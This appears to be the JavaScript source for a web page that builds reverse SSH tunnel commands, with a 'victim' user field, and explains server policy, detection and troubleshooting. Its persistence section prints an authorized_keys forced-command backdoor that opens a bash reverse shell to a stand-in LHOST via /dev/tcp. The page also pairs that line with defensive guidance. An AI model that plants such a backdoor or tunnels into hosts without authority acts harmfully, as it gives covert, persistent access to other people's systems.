import {
  buildConnectCommand,
  buildSshHostBlock,
  buildSshInvocation,
  buildSshScript,
  buildSshShareHash,
  defaultSshState,
  normalizeSshState,
  renderSshDiagram,
  sshStateFromQuery,
  validateSsh,
} from '../ssh.js';
import { loadSshState, saveSshState } from '../storage.js';
import {
  confirmDialog,
  copyText,
  debounce,
  downloadText,
  esc,
  icon,
  toast,
} from '../ui.js';

let state = null;
let outputTab = 'target';

function setPath(object, path, value) {
  const parts = path.split('.');
  let target = object;
  for (let index = 0; index < parts.length - 1; index += 1) target = target[parts[index]];
  target[parts[parts.length - 1]] = value;
}

function persist() {
  const result = saveSshState(state);
  if (!result.ok) toast('Could not save the SSH draft in this browser.', { tone: 'danger' });
}

const persistSoon = debounce(() => persist(), 250);

function optionCard(key, label, help, active) {
  return `<label class="toggle-card ${active ? 'active' : ''}">
    <input type="checkbox" data-ssh-option="${esc(key)}" ${active ? 'checked' : ''}>
    <span class="toggle-box">${icon('check', 14)}</span>
    <span><strong>${esc(label)}</strong><small>${esc(help)}</small></span>
  </label>`;
}

function renderSshForm() {
  return `<div class="ssh-form">
    <section class="builder-section">
      <div class="builder-section-head"><span class="builder-step">01</span><div><h2>Relay</h2><p>The public or reachable host that accepts the target's outbound SSH session.</p></div></div>
      <div class="form-grid">
        <label class="field"><span class="field-label">Relay host <span class="required-dot">*</span></span>
          <input data-ssh-path="relay.host" value="${esc(state.relay.host)}" placeholder="relay.example.com" spellcheck="false" autocomplete="off">
          <small class="field-help">A VPS, bastion or any SSH server reachable from the target. Change the example before use.</small>
        </label>
        <label class="field"><span class="field-label">Relay SSH port</span>
          <input data-ssh-path="relay.port" value="${esc(state.relay.port)}" placeholder="22" inputmode="numeric" maxlength="5">
          <small class="field-help">The port the target connects to. Usually 22.</small>
        </label>
        <label class="field"><span class="field-label">Relay user <span class="required-dot">*</span></span>
          <input data-ssh-path="relay.user" value="${esc(state.relay.user)}" placeholder="operator" spellcheck="false" autocomplete="off">
          <small class="field-help">The account on the relay that accepts the target's key.</small>
        </label>
        <label class="field"><span class="field-label">Identity file (target side)</span>
          <input data-ssh-path="relay.identity" value="${esc(state.relay.identity)}" placeholder="~/.ssh/id_ed25519" spellcheck="false" autocomplete="off">
          <small class="field-help">Path only; never paste a private key. Leave empty to use the target's SSH agent or config.</small>
        </label>
      </div>
      <div class="callout info">${icon('info')}<p><strong>The target initiates this connection.</strong> The relay needs sshd and a key or credential for the target account. OpenSSH on the target does the rest.</p></div>
    </section>

    <section class="builder-section">
      <div class="builder-section-head"><span class="builder-step">02</span><div><h2>Remote forward</h2><p>What the relay listens on, and which service on the target it forwards back to.</p></div></div>
      <div class="form-grid">
        <label class="field"><span class="field-label">Remote bind address</span>
          <input data-ssh-path="remote.bind" value="${esc(state.remote.bind)}" placeholder="127.0.0.1" spellcheck="false">
          <small class="field-help">Keep 127.0.0.1 so only the relay can reach it. Wildcards need GatewayPorts and a good reason.</small>
        </label>
        <label class="field"><span class="field-label">Remote port <span class="required-dot">*</span></span>
          <input data-ssh-path="remote.port" value="${esc(state.remote.port)}" placeholder="2222" inputmode="numeric" maxlength="5">
          <small class="field-help">The port that will be opened on the relay. Ports below 1024 may need privilege.</small>
        </label>
        <label class="field"><span class="field-label">Target host (target side) <span class="required-dot">*</span></span>
          <input data-ssh-path="target.host" value="${esc(state.target.host)}" placeholder="127.0.0.1" spellcheck="false">
          <small class="field-help">A service the target can reach. Usually the target's own sshd on 127.0.0.1:22.</small>
        </label>
        <label class="field"><span class="field-label">Target port (target side) <span class="required-dot">*</span></span>
          <input data-ssh-path="target.port" value="${esc(state.target.port)}" placeholder="22" inputmode="numeric" maxlength="5">
          <small class="field-help">If sshd is not running, this tunnel will have nothing to forward to.</small>
        </label>
        <label class="field"><span class="field-label">Victim SSH user (for the connect command)</span>
          <input data-ssh-path="victimUser" value="${esc(state.victimUser)}" placeholder="victim" spellcheck="false" autocomplete="off">
          <small class="field-help">The account you will use on the target when connecting through the relay.</small>
        </label>
      </div>
      <div class="callout warn">${icon('warning')}<p><strong>This is a tunnel, not a shell.</strong> If the target has no sshd or another shell-bearing service, use the <a href="#/">reverse shell generator</a> instead. A tunnel to a dead port still looks technically alive.</p></div>
    </section>

    <section class="builder-section">
      <div class="builder-section-head"><span class="builder-step">03</span><div><h2>Reliability and review</h2><p>Fail loudly, detect dead paths and keep the session tunnel-only.</p></div></div>
      <div class="option-toggle-grid">
        ${optionCard('identitiesOnly', 'IdentitiesOnly=yes', 'Offer only the configured key.', state.options.identitiesOnly)}
        ${optionCard('exitOnForwardFailure', 'ExitOnForwardFailure', 'Abort if the relay cannot bind the port.', state.options.exitOnForwardFailure)}
        ${optionCard('serverAlive', 'Keepalives', 'Detect a dead NAT path after 90 seconds.', state.options.serverAlive)}
        ${optionCard('noShell', 'Tunnel only (-N)', 'Do not open a second shell on the relay.', state.options.noShell)}
        ${optionCard('compression', 'Compression', 'Usually unnecessary; review the trade-off.', state.options.compression)}
        ${optionCard('verbose', 'Verbose (-v)', 'Useful for diagnosis; redact logs.', state.options.verbose)}
        ${optionCard('persistent', 'Reconnect loop', 'Generate a script that restarts ssh.', state.options.persistent)}
      </div>
      ${state.options.persistent ? `<div class="callout warn">${icon('warning')}<p><strong>The generated script retries forever.</strong> For production, run it under systemd, launchd or another service manager with bounded retries and alerting.</p></div>` : ''}
      ${!state.options.noShell ? `<div class="callout info">${icon('info')}<p><strong>A remote shell is also requested.</strong> Without <code>-N</code>, ssh opens a shell on the relay as well as the forward. That is usually unnecessary for a dedicated tunnel.</p></div>` : ''}
    </section>

    <div class="builder-bottom-actions">
      <button class="btn btn-ghost" type="button" data-action="reset-ssh">${icon('reset')}Reset example</button>
      <button class="btn btn-ghost" type="button" data-action="share-ssh">${icon('share')}Copy share link</button>
    </div>
  </div>`;
}

function activeOutput(invocation, connect, hostBlock, script) {
  switch (outputTab) {
    case 'connect': return { text: connect, label: 'Connect-back command', note: 'Run this on the relay (or reach the forwarded port through another path).', file: 'connect.txt' };
    case 'host': return { text: hostBlock, label: 'SSH Host block', note: 'Append this to ~/.ssh/config on the target side. It uses the two-argument RemoteForward form.', file: 'reverse-relay.conf' };
    case 'script': return { text: script, label: 'Tunnel script', note: 'Review, chmod +x and run this on the target. It contains no private keys or passphrases.', file: 'reverse-ssh-tunnel.sh' };
    default: return { text: invocation.oneLiner, label: 'Target command', note: 'Run this on the target side. The target must be able to reach the relay outbound.', file: 'target-command.sh' };
  }
}

function renderFindings(validation) {
  const findings = [...validation.findings].sort((a, b) => {
    const order = { error: 0, warning: 1, recommendation: 2 };
    return (order[a.severity] ?? 9) - (order[b.severity] ?? 9);
  });
  return `<section class="panel-card ssh-findings">
    <div class="panel-card-head">
      <div><span class="eyebrow">Review</span><h2>${esc(validation.status)}</h2><p>${validation.counts.error} error${validation.counts.error === 1 ? '' : 's'}, ${validation.counts.warning} warning${validation.counts.warning === 1 ? '' : 's'}, ${validation.counts.recommendation} recommendation${validation.counts.recommendation === 1 ? '' : 's'}.</p></div>
      <span class="pill ${validation.blocking ? 'danger' : validation.counts.warning ? 'warn' : 'ok'}">${validation.blocking ? icon('error', 13) : validation.counts.warning ? icon('warning', 13) : icon('check', 13)}${validation.blocking ? 'Blocked' : validation.counts.warning ? 'Review' : 'Ready'}</span>
    </div>
    ${validation.errors.length ? `<div class="callout danger">${icon('error')}<div><strong>Blocking field errors</strong><ul>${validation.errors.map((error) => `<li>${esc(error)}</li>`).join('')}</ul></div></div>` : ''}
    ${findings.length ? `<div class="compact-findings">${findings.map((finding) => `<div class="compact-finding severity-${esc(finding.severity)}">
      <span class="pill tiny ${finding.severity === 'error' ? 'danger' : finding.severity === 'warning' ? 'warn' : 'accent'}">${esc(finding.severity)}</span>
      <div><strong>${esc(finding.title)}</strong><span>${esc(finding.detail)}</span>${finding.fix ? `<span class="finding-fix">${icon('arrow', 12)} ${esc(finding.fix)}</span>` : ''}</div>
    </div>`).join('')}</div>` : `<div class="callout ok">${icon('check')}<p>No review findings. This does not test the relay's live policy, the target's sshd or the actual route.</p></div>`}
  </section>`;
}

function renderExplanation(invocation) {
  return `<section class="panel-card explanation-card">
    <div class="panel-card-head">
      <div><span class="eyebrow">Argument by argument</span><h2>What the target command does</h2><p>Every flag is listed with its purpose. If you cannot explain a flag, remove it before running the command.</p></div>
    </div>
    <div class="explain-table">
      ${invocation.explanation.map((row) => `<div class="explain-row"><code>ssh ${esc(row.args.join(' '))}</code><span>${esc(row.reason)}</span></div>`).join('')}
    </div>
  </section>`;
}

function renderSshOutput() {
  const invocation = buildSshInvocation(state);
  const connect = buildConnectCommand(state);
  const hostBlock = buildSshHostBlock(state);
  const script = buildSshScript(state, { generatedAt: new Date().toISOString() });
  const validation = validateSsh(state);
  const active = activeOutput(invocation, connect, hostBlock, script);
  const disabled = validation.blocking ? 'disabled' : '';
  const tabs = [
    ['target', 'Target command'],
    ['connect', 'Connect-back'],
    ['host', 'Host block'],
    ['script', '.sh script'],
  ];
  return `<section class="output-card ssh-output-card">
    <div class="output-card-head">
      <div><span class="eyebrow">Launch artifacts</span><h2>${esc(active.label)}</h2></div>
      <span class="pill ${validation.blocking ? 'danger' : validation.counts.warning ? 'warn' : 'ok'}">${validation.blocking ? `${validation.counts.error} blocking` : validation.counts.warning ? `${validation.counts.warning} review` : 'ready'}</span>
    </div>
    <div class="output-tabs" role="tablist" aria-label="SSH output format">
      ${tabs.map(([id, label]) => `<button class="tab" type="button" role="tab" data-ssh-tab="${id}" aria-selected="${outputTab === id}">${esc(label)}</button>`).join('')}
    </div>
    <div class="output-pane">
      <pre class="output-code ${outputTab === 'script' ? 'output-script' : ''}"><code>${esc(active.text)}</code></pre>
      <p class="output-note">${esc(active.note)}</p>
      <div class="output-actions">
        <button class="btn btn-primary btn-sm" type="button" data-action="copy-ssh" ${disabled}>${icon('copy')}Copy ${esc(active.label.toLowerCase())}</button>
        <button class="btn btn-ghost btn-sm" type="button" data-action="download-ssh" ${disabled}>${icon('download')}Download</button>
        <button class="btn btn-ghost btn-sm" type="button" data-action="copy-both-ssh" ${disabled}>${icon('layers')}Copy both commands</button>
      </div>
    </div>
    ${validation.blocking ? `<div class="callout danger">${icon('error')}<p><strong>Output actions are disabled until the blocking fields are fixed.</strong> The example host is not a real relay; replace it before use.</p></div>` : `<div class="callout info">${icon('info')}<p><strong>Copy both</strong> puts the target command and the relay-side connect command in order, with comments. Review both sides before using them.</p></div>`}
  </section>`;
}

function renderSshLower() {
  const invocation = buildSshInvocation(state);
  const validation = validateSsh(state);
  return `<div class="ssh-lower">
    <section class="panel-card diagram-card">
      <div class="panel-card-head">
        <div><span class="eyebrow">Path map</span><h2>Who connects to whom?</h2><p>The target initiates the SSH transport to the relay. The operator connects to the relay's forwarded port; the relay forwards the stream back to the target.</p></div>
      </div>
      ${renderSshDiagram(state)}
      <div class="diagram-legend">
        <span><i class="legend-line solid"></i>SSH transport</span>
        <span><i class="legend-line dashed"></i>Forwarding path</span>
        <span>${icon('lock', 14)}Generated locally; no topology is uploaded.</span>
      </div>
    </section>
    ${renderExplanation(invocation)}
    ${renderFindings(validation)}
  </div>`;
}

function refreshSshOutputs() {
  const output = document.getElementById('ssh-output');
  const lower = document.getElementById('ssh-lower');
  if (output) output.innerHTML = renderSshOutput();
  if (lower) lower.innerHTML = renderSshLower();
}

function renderPage() {
  return `<header class="page-head ssh-hero">
    <div class="page-head-copy">
      <span class="eyebrow">SSH reverse studio · deeper than a one-liner</span>
      <h1>Reach a host behind NAT with <em>SSH itself</em>.</h1>
      <p class="page-lede">Build the reverse tunnel properly: a target-initiated SSH session, a relay that listens, and a reviewed command for each side. The same page explains server policy, exposure, forced-command persistence and detection.</p>
      <div class="hero-actions">
        <a class="btn btn-primary" href="#/ssh" data-action="focus-builder">${icon('sliders')}Build the tunnel</a>
        <a class="btn btn-ghost" href="#/learn/ssh-reverse-tunnels">${icon('book')}Read the deep dive</a>
        <a class="btn btn-ghost" href="https://github.com/RogerBergling/ssh" target="_blank" rel="noopener noreferrer">${icon('github')}My SSH Workbench</a>
      </div>
    </div>
    <aside class="ssh-pattern-side">
      <div class="ssh-pattern-card">
        <span class="pill accent">Three different things</span>
        <div class="ssh-pattern-row"><strong>Reverse tunnel</strong><span><code>-R</code> through a relay</span></div>
        <div class="ssh-pattern-row"><strong>Forced command</strong><span><code>authorized_keys</code> callback</span></div>
        <div class="ssh-pattern-row"><strong>Shell over SSH</strong><span>you already have access</span></div>
      </div>
    </aside>
  </header>
  <div class="use-strip">
    <span class="pill ok">${icon('lock', 13)}Local only</span>
    <span class="pill warn">${icon('shield', 13)}Authorized use only</span>
    <span class="use-strip-copy">The builder does not connect to anything. It generates reviewed text from your inputs.</span>
    <a class="use-strip-link" href="#/learn/responsible-use">Read the rules ${icon('arrow', 13)}</a>
  </div>

  <div class="ssh-layout">
    <div id="ssh-form-holder">${renderSshForm()}</div>
    <aside class="ssh-side"><div id="ssh-output"></div></aside>
  </div>
  <div id="ssh-lower"></div>

  <section class="ssh-deep">
    <div class="section-head"><div><span class="eyebrow">Understand the path</span><h2>What “reverse SSH” actually means</h2><p>Three patterns get the same label. Choose the one that matches what you have, not the one that sounds most dramatic.</p></div></div>
    <div class="pattern-grid">
      <article class="pattern-card is-used">
        <span class="pill accent">This builder</span>
        <h3>Reverse SSH tunnel</h3>
        <p>The target opens an outbound SSH connection to a relay and requests a remote forward. You connect to the relay's listener. This is how a machine behind NAT becomes reachable without an inbound port.</p>
        <code class="pattern-code">ssh -N -R 127.0.0.1:2222:127.0.0.1:22 operator@relay</code>
      </article>
      <article class="pattern-card">
        <span class="pill violet">Persistence pattern</span>
        <h3>Forced-command key</h3>
        <p>A key in <code>authorized_keys</code> runs a fixed command when it authenticates. It is used for automation and is also a backdoor technique. Treat an unexplained <code>command=</code> entry as an incident signal.</p>
        <code class="pattern-code">command="...",no-pty ssh-ed25519 AAAA...</code>
      </article>
      <article class="pattern-card">
        <span class="pill ok">You have access</span>
        <h3>Shell over SSH</h3>
        <p>You already have authorized SSH access and want a PTY or a reverse callback inside that session. No reverse tunnel is required; start with an interactive shell and upgrade it.</p>
        <code class="pattern-code">ssh -t user@host 'exec bash -l'</code>
      </article>
    </div>

    <div class="ssh-deep-grid">
      <section class="panel-card">
        <div class="panel-card-head"><div><span class="eyebrow">Step by step</span><h2>Build and test the tunnel</h2></div></div>
        <ol class="learn-steps">
          <li><strong>Prepare the relay.</strong><p>The relay needs an SSH server, an account for the target, and a policy that permits remote forwarding. Put the target's public key in the relay account's <code>authorized_keys</code>.</p></li>
          <li><strong>Start the target side.</strong><p>Run the generated command on the target. Keep <code>ExitOnForwardFailure=yes</code> so a failed bind is visible, and keep <code>-N</code> so the session is tunnel-only.</p></li>
          <li><strong>Connect on the relay side.</strong><p>From the relay, connect to <code>127.0.0.1:2222</code> with the target's SSH user. If you bound a wildcard and GatewayPorts allows it, you can connect from another host.</p></li>
          <li><strong>Verify, then clean up.</strong><p>Check the relay's listener with <code>ss -ltnp</code>. When finished, stop the target-side ssh process and close the session. Do not leave a reverse tunnel running unattended.</p></li>
        </ol>
      </section>
      <section class="panel-card">
        <div class="panel-card-head"><div><span class="eyebrow">Server policy</span><h2>Why a forward can be refused</h2></div></div>
        <ul class="ssh-check-list">
          <li><code>AllowTcpForwarding no</code> rejects every forward, even with a valid key.</li>
          <li><code>PermitOpen</code> can restrict which target hosts and ports may be reached.</li>
          <li><code>GatewayPorts no</code> forces remote binds to loopback; a wildcard request may be silently narrowed.</li>
          <li>A port already listening on the relay produces <em>remote port forwarding failed for listen port</em>.</li>
          <li><code>administratively prohibited</code> usually means forwarding policy, not a broken network.</li>
        </ul>
        <div class="callout info">${icon('info')}<p>Read the relay's <code>sshd -T</code> and logs before changing the command. A tunnel that “does nothing” may be a policy decision working exactly as designed.</p></div>
      </section>
    </div>

    <section class="panel-card ssh-forced-card">
      <div class="panel-card-head"><div><span class="eyebrow">Persistence and detection</span><h2>The forced-command pattern</h2><p>This is educational, not a button. A key with a forced command can execute a callback whenever it authenticates.</p></div></div>
      <div class="code-block">
        <div class="code-block-head"><span>authorized_keys · conceptual example</span></div>
        <pre><code>command="bash -c 'bash -i &gt;&amp; /dev/tcp/LHOST/LPORT 0&gt;&amp;1'",no-agent-forwarding,no-port-forwarding,no-pty,no-user-rc ssh-ed25519 AAAA... comment</code></pre>
      </div>
      <div class="split-note-grid">
        <div class="callout warn">${icon('warning')}<p><strong>If you find this on a host you defend:</strong> preserve the line and its metadata, identify the key owner, review auth logs and check for other persistence. Do not simply delete it and assume the investigation is complete.</p></div>
        <div class="callout ok">${icon('shield')}<p><strong>If you administer the host:</strong> use per-purpose keys, short-lived certificates, <code>AllowUsers</code>, source restrictions and configuration management. Do not share one key with a hard-coded callback.</p></div>
      </div>
    </section>

    <section class="panel-card">
      <div class="panel-card-head"><div><span class="eyebrow">Defend and detect</span><h2>What a reverse SSH tunnel looks like from the other side</h2></div></div>
      <div class="ssh-defense-grid">
        <div class="security-item">${icon('network')}<div><strong>Unexpected outbound SSH</strong><span>Servers and containers that normally do not initiate SSH to the internet deserve an alert, especially long-lived sessions.</span></div></div>
        <div class="security-item">${icon('radio')}<div><strong>New relay listeners</strong><span>A remote forward opens a listening port on the relay. Inventory listeners and review who can reach them.</span></div></div>
        <div class="security-item">${icon('key')}<div><strong>authorized_keys review</strong><span>Look for <code>command=</code>, <code>from=</code>, unknown comments and keys without an owner.</span></div></div>
        <div class="security-item">${icon('shield')}<div><strong>Policy first</strong><span><code>AllowTcpForwarding</code>, <code>PermitOpen</code> and <code>GatewayPorts</code> are the controls; monitoring is the backstop.</span></div></div>
      </div>
    </section>

    <section class="panel-card">
      <div class="panel-card-head"><div><span class="eyebrow">When it fails</span><h2>A short troubleshooting table</h2></div></div>
      <div class="table-scroll"><table class="learn-table">
        <thead><tr><th>Symptom</th><th>First check</th></tr></thead>
        <tbody>
          <tr><td>“remote port forwarding failed for listen port”</td><td>Port already bound on the relay, privilege below 1024, or forwarding policy.</td></tr>
          <tr><td>“administratively prohibited”</td><td><code>AllowTcpForwarding</code>, <code>PermitOpen</code> and the relay's sshd log.</td></tr>
          <tr><td>Session opens, no listener on relay</td><td><code>ExitOnForwardFailure</code>, the requested bind, and <code>GatewayPorts</code>.</td></tr>
          <tr><td>Connect succeeds, then closes</td><td>The forwarded target service or the target's sshd is not running; the tunnel itself worked.</td></tr>
          <tr><td>Tunnel dies after idle time</td><td>Keepalives, NAT timeout, and a service manager for the target-side client.</td></tr>
        </tbody>
      </table></div>
    </section>

    <div class="ssh-credit">
      ${icon('github', 18)}
      <p>The builder structure, quoting model and Host-block format are adapted from my own <a href="https://github.com/RogerBergling/ssh" target="_blank" rel="noopener noreferrer">SSH Workbench</a>. Read the full <a href="#/learn/ssh-reverse-tunnels">SSH reverse tunnels article</a> for the wider policy and detection story.</p>
    </div>
  </section>`;
}

function shareSsh() {
  const url = new URL(window.location.href);
  url.hash = buildSshShareHash(state);
  copyText(url.toString(), 'SSH share link copied. It contains the relay, target and forward fields.');
}

function copyActiveOutput() {
  const invocation = buildSshInvocation(state);
  const connect = buildConnectCommand(state);
  const hostBlock = buildSshHostBlock(state);
  const script = buildSshScript(state, { generatedAt: new Date().toISOString() });
  const active = activeOutput(invocation, connect, hostBlock, script);
  copyText(active.text, `${active.label} copied.`);
}

function downloadActiveOutput() {
  const invocation = buildSshInvocation(state);
  const connect = buildConnectCommand(state);
  const hostBlock = buildSshHostBlock(state);
  const script = buildSshScript(state, { generatedAt: new Date().toISOString() });
  const active = activeOutput(invocation, connect, hostBlock, script);
  downloadText(active.file, `${active.text}\n`, 'text/plain;charset=utf-8');
  toast(`Downloaded ${active.file}.`, { tone: 'ok' });
}

function copyBothCommands() {
  const invocation = buildSshInvocation(state);
  const connect = buildConnectCommand(state);
  const text = `# 1. On the target (the machine behind NAT)\n${invocation.oneLiner}\n\n# 2. On the relay (or wherever the remote bind allows)\n${connect}\n\n# Keep the target-side SSH session running. Stop it when the authorized work is complete.`;
  copyText(text, 'Both commands copied with run-order comments.');
}

function onViewInput(event) {
  const input = event.target;
  if (input.matches('[data-ssh-path]')) {
    setPath(state, input.dataset.sshPath, input.value);
    state = normalizeSshState(state);
    persistSoon();
    refreshSshOutputs();
  }
}

function onViewChange(event) {
  const input = event.target;
  if (input.matches('[data-ssh-path]')) {
    setPath(state, input.dataset.sshPath, input.value);
    state = normalizeSshState(state);
    persist();
    refreshSshOutputs();
  }
  if (input.matches('[data-ssh-option]')) {
    state.options[input.dataset.sshOption] = input.checked;
    input.closest('.toggle-card')?.classList.toggle('active', input.checked);
    state = normalizeSshState(state);
    persist();
    refreshSshOutputs();
  }
}

function onViewClick(event) {
  const tab = event.target.closest('[data-ssh-tab]');
  if (tab) {
    outputTab = tab.dataset.sshTab;
    refreshSshOutputs();
    return;
  }
  const action = event.target.closest('[data-action]')?.dataset.action;
  if (!action) return;
  switch (action) {
    case 'share-ssh': shareSsh(); break;
    case 'copy-ssh': copyActiveOutput(); break;
    case 'download-ssh': downloadActiveOutput(); break;
    case 'copy-both-ssh': copyBothCommands(); break;
    case 'reset-ssh':
      confirmDialog({
        title: 'Reset the SSH builder?',
        message: 'The relay, forward, target and option fields will return to the example values.',
        confirmLabel: 'Reset builder',
        tone: 'danger',
      }).then((ok) => {
        if (!ok) return;
        state = defaultSshState();
        saveSshState(state);
        document.getElementById('ssh-form-holder').innerHTML = renderSshForm();
        refreshSshOutputs();
        toast('SSH builder reset to the example.', { tone: 'ok' });
      });
      break;
    case 'focus-builder':
      document.querySelector('.ssh-layout')?.scrollIntoView({ behavior: 'smooth', block: 'start' });
      break;
    default: break;
  }
}

export function renderSshPage(view, query) {
  const saved = loadSshState();
  let base = normalizeSshState(saved || defaultSshState());
  const hasQuery = ['relay', 'rport', 'ruser', 'rportfwd', 'bind', 'target', 'tport', 'vuser'].some((key) => query.has(key));
  if (hasQuery) base = sshStateFromQuery(query, base);
  state = normalizeSshState(base);
  if (hasQuery) history.replaceState(null, '', '#/ssh');
  view.innerHTML = renderPage();
  refreshSshOutputs();
  const onClick = (event) => onViewClick(event);
  const onInput = (event) => onViewInput(event);
  const onChange = (event) => onViewChange(event);
  view.addEventListener('click', onClick);
  view.addEventListener('input', onInput);
  view.addEventListener('change', onChange);
  persist();
  return () => {
    view.removeEventListener('click', onClick);
    view.removeEventListener('input', onInput);
    view.removeEventListener('change', onChange);
    persist();
  };
}
